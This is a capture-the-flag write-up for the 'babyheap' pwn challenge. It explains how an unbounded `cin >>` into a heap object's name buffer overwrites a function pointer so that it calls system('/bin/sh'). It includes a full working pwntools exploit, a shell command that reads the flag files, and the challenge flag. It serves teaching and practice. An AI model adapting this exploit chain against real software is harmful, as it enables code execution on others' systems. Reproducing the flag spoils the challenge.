---
title: "babyheap — pwn"
date: "2026-05-30"
---

# babyheap · pwn · 100 pts

**Flag:** `grey{b4by_st3p5_1n_babY_h34P!}`

## Challenge

> _(challenge description unavailable — not captured from CTFd)_

Connection: `nc <host> <port>` via `pwn.red/jail` (Ubuntu 22.04 rootfs). Flag at
`/srv/app/flag.txt` (visible inside the jail as `./flag.txt` and `/app/flag.txt`).

## Recon

`handout/` contained:

| file | description |
|---|---|
| `babyheap.cpp` | full C++ source, ~90 lines |
| `babyheap` | x86-64 ELF, PIE, dynamically linked, not stripped |
| `Dockerfile` | `pwn.red/jail` + Ubuntu 22.04 userland |
| `flag.txt` | dummy `grey{test_flag}` placeholder |

`solve/libc-ubuntu2204.so.6` was added alongside the exploit — the jail ships the Ubuntu
22.04 glibc, so offsets between `malloc` and `system` are fixed and verifiable against that
exact library.

**Binary:** x86-64 PIE, dynamically linked against Ubuntu 22.04 glibc (2.35). No source-level
hardening on the dangerous path; the bug is a trivial `cin >>` overflow.

**Program structure.** A menu-driven C++ app:

- `class Monkey` — `int arms`, `int legs`, `char name[32]`. Max 10, stored in a
  `std::vector<Monkey>` with `reserve(10)`.
- `class Greycat` — `int legs`, `char name[32]`, `void (*speak)(char[]) = meow`. Max 10,
  same pattern.
- Menu option 1 / 2 — construct a `Monkey` / `Greycat` via `emplace_back()`.
- Menu option 3 — call `greycats[idx].talk()`, which does `speak(name)`.
- Menu option **6767** — `cout << (void *) malloc`. A deliberate leak.

The `Greycat` constructor reads into `name` with:

```cpp
cin >> name;
```

`cin >>` reads until any whitespace byte (`\x09`–`\x0d`, `\x20`) or EOF, with **no width
limit**. `name` is 32 bytes. This is the entire vulnerability.

## Vulnerability / key insight

**Unbounded `cin >>` overflows a heap-stored object's function pointer.**

The `Greycat` object is laid out in memory (x86-64, no padding surprises) as:

```
+0x00  int  legs    (4 bytes)
+0x04  char name[32]        <-- cin >> writes here, unlimited
+0x24  (4 bytes implicit padding — struct alignment)
+0x28  void (*speak)(char[])   <-- function pointer, overwritten at name + 0x24
```

`cin >>` starts at `+0x04` and will write until whitespace. The function pointer `speak`
sits at offset `+0x28` from the object base, i.e., 36 bytes (`0x24`) past the start of
`name`. Writing 36 bytes of "filler" followed by 8 bytes of address overwrites `speak`
in-place on the heap.

`talk()` then calls `speak(name)` — it passes the object's own `name` field as the first
argument. If `speak` is redirected to `system`, the call becomes `system(name)`. So the
payload must start with a valid shell command: `/bin/sh\0`.

**The ASLR wrinkle.** Because the binary is PIE, `system`'s address is randomized each run.
The `6767` menu leak gives us `malloc`'s address, from which `system` is at a fixed offset
within the same libc (Ubuntu 22.04 glibc 2.35: `system = malloc - 0x54330`). However,
`cin >>` stops on whitespace bytes; on roughly 1-in-10 ASLR draws the low bytes of
`system`'s address will contain a whitespace byte (`\x09`–`\x0d` or `\x20`), which would
truncate the write and leave `speak` with a garbage partial address. The solution is to
check for bad bytes after computing the address and simply **reconnect** for a fresh ASLR
draw — each new connection gets a new randomization. With 25 retries available this almost
always lands within 7 attempts.

**General technique.** This is the textbook *heap object confusion via linear overflow into a
function pointer*. It works whenever:

1. A field before the target pointer admits an unbounded (or under-bounded) write.
2. The object is used polymorphically through that pointer shortly after construction.
3. The attacker controls the argument passed to the hijacked pointer (here: `name` itself).

The pattern is extremely common in C++ code that mixes fixed-size `char[]` buffers and
function/vtable pointers in the same object without separation.

## Exploitation

### Step 1 — leak `malloc` to compute `system`

Send `6767` as the menu choice. The binary prints the raw pointer:

```
cout << (void *) malloc
```

Parse the hex address, subtract `0x54330` (the fixed `malloc` -> `system` delta in
Ubuntu 22.04 glibc 2.35), and check no byte in the resulting 8-byte little-endian
representation is a whitespace byte. If any is, close and retry.

### Step 2 — build and send the overflow payload

Craft:

```
payload  = b'/bin/sh\x00'
payload += b'A' * (0x24 - 8)    # pad to offset 0x24 (= 36 bytes from name start)
payload += p64(system)           # overwrite speak @ +0x28
```

Total length: `8 + 28 + 8 = 44 bytes` past the start of `name`.

Send menu option `2` to create a new `Greycat`. When prompted for the name, send the
payload. `cin >>` copies it over `name`, through the 4 alignment bytes, and writes the
8-byte `system` address over `speak`. The `Greycat` object now has `speak = &system` and
`name = "/bin/sh\0"`.

### Step 3 — trigger the call

Send menu option `3`, greycat index `0`. The binary calls `greycats[0].talk()`, which
executes `speak(name)`, i.e., `system("/bin/sh")`. A shell spawns.

### Step 4 — read the flag

With a shell in the jail, read the flag from `./flag.txt` (the jail chroots into `/srv`,
the CWD is `/app`):

```sh
cat /app/flag.txt flag.txt /srv/app/flag.txt /flag.txt /flag* 2>/dev/null
```

The exploit retried 7 times on the live remote before landing a whitespace-free ASLR draw.

### Full exploit

```python
#!/usr/bin/env python3
# babyheap - Grey Cat The Flag 2026
#
# Bug: Greycat::Greycat() does `cin >> name` into char name[32] (offset +4 in the
#      object) with NO bound. The object layout is:
#         +0x00 int  legs = 4
#         +0x04 char name[32]            <-- unbounded cin>> read starts here
#         +0x28 void (*speak)(char[]) = meow   <-- function pointer at offset 40
#      So a 36-byte overflow past name reaches speak and overwrites it.
#      talk() does  speak(this+4)  i.e. speak(name).
#
# Chain:
#   - menu option 6767 leaks &malloc  -> libc base (system = malloc - 0x54330)
#   - create greycat 0, overflow name = "/bin/sh\0" + pad to +0x28 + p64(system)
#   - talk(0) -> system(name) == system("/bin/sh") -> shell -> cat flag
#
# Note: the overwrite is delivered via `cin >> name`, which stops at any whitespace
#   byte (0x09-0x0d, 0x20). With remote ASLR on, the variable bytes of the `system`
#   address occasionally contain such a byte (~1-in-10 connections) and the write
#   would truncate. We just reconnect for a fresh ASLR draw and retry.
#
# Usage:
#   local : python3 exploit.py
#   remote: HOST=<h> PORT=<p> python3 exploit.py REMOTE      (auto-retries)
#
import os, re
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

EXE = os.environ.get('BABYHEAP_BIN',
        os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'handout', 'babyheap'))
elf = ELF(EXE, checksec=False)

# system - malloc offset: identical across the ubuntu:22.04 jail libc and the
# toolbox glibc 2.35 (verified). Leaked malloc makes this version-robust anyway.
SYSTEM_FROM_MALLOC = -0x54330

WHITESPACE = b'\x09\x0a\x0b\x0c\x0d\x20'

def start():
    if args.REMOTE:
        host = os.environ.get('HOST', args.HOST or 'localhost')
        port = int(os.environ.get('PORT', args.PORT or 0))
        return remote(host, port)
    return process([EXE])

def menu(io):
    io.recvuntil(b'3. Make greycat talk\n')

def attempt():
    io = start()
    try:
        # 1. leak malloc -> compute system
        menu(io)
        io.sendline(b'6767')
        leak = int(io.recvline().strip(), 16)
        system = leak + SYSTEM_FROM_MALLOC
        log.info('malloc @ %#x  ->  system @ %#x' % (leak, system))

        # name @ +0x04, speak @ +0x28  -> 0x24 (36) filler then overwrite speak
        payload  = b'/bin/sh\x00'
        payload += b'A' * (0x24 - len(payload))
        payload += p64(system)
        if any(b in payload for b in WHITESPACE):
            log.warning('system addr has a whitespace byte (cin>> would truncate) -> reconnect')
            io.close()
            return None

        # 2. create greycat 0 with the overflowing name
        menu(io)
        io.sendline(b'2')
        io.recvuntil(b'Enter greycat name:')
        io.sendline(payload)
        io.recvuntil(b'created!')

        # 3. talk(0) -> system("/bin/sh")
        menu(io)
        io.sendline(b'3')
        io.recvuntil(b'index:')
        io.sendline(b'0')

        if args.INTERACTIVE:
            io.interactive()
            return True

        # pwn.red/jail chroots into /srv and runs /app/run (cwd /app);
        # flag /srv/app/flag.txt -> visible as /app/flag.txt and ./flag.txt inside.
        io.sendline(b'echo PWNED_$(id -u); cat /app/flag.txt flag.txt /srv/app/flag.txt /flag.txt /flag* 2>/dev/null')
        data = io.recvuntil(b'}', timeout=5)
        m = re.search(rb'grey\{[^}]*\}', data)
        if m:
            log.success('FLAG: %s' % m.group().decode())
            io.close()
            return True
        if b'PWNED_' in data:
            log.success('shell obtained (no flag matched); raw: %r' % data)
            io.close()
            return True
        log.warning('no shell output: %r' % data)
        io.close()
        return None
    except (EOFError, ValueError) as e:
        log.warning('attempt failed (%s) -> retry' % e)
        try: io.close()
        except Exception: pass
        return None

tries = int(os.environ.get('TRIES', '25')) if args.REMOTE else 1
for i in range(tries):
    if attempt():
        break
    if args.REMOTE:
        log.info('retry %d/%d' % (i + 1, tries))
else:
    log.failure('exhausted retries')
```

## Flag & lesson

`grey{b4by_st3p5_1n_babY_h34P!}`

An unbounded `cin >>` into a fixed `char[]` field of a heap-allocated C++ object let us
overflow directly into the function pointer that followed it in the same struct. Because
`talk()` passes `name` as the argument to `speak`, redirecting `speak` to `system` with
`"/bin/sh\0"` at the front of `name` gives a shell in a single write. The deliberate
`6767` menu option makes it a teach-by-example libc leak (`&malloc` -> libc base -> system
offset), removing the need for any other information-disclosure primitive. The only
operational friction was the `cin >>` whitespace constraint on the ASLR-randomized address:
reconnect-and-retry handles it in at most a handful of attempts. Takeaway: whenever a
C++ object stores a function pointer after an unsized character buffer in the same
allocation, look for `cin >>` / `gets` / `scanf("%s")` — any of those turns the layout
into an instant one-shot hijack.
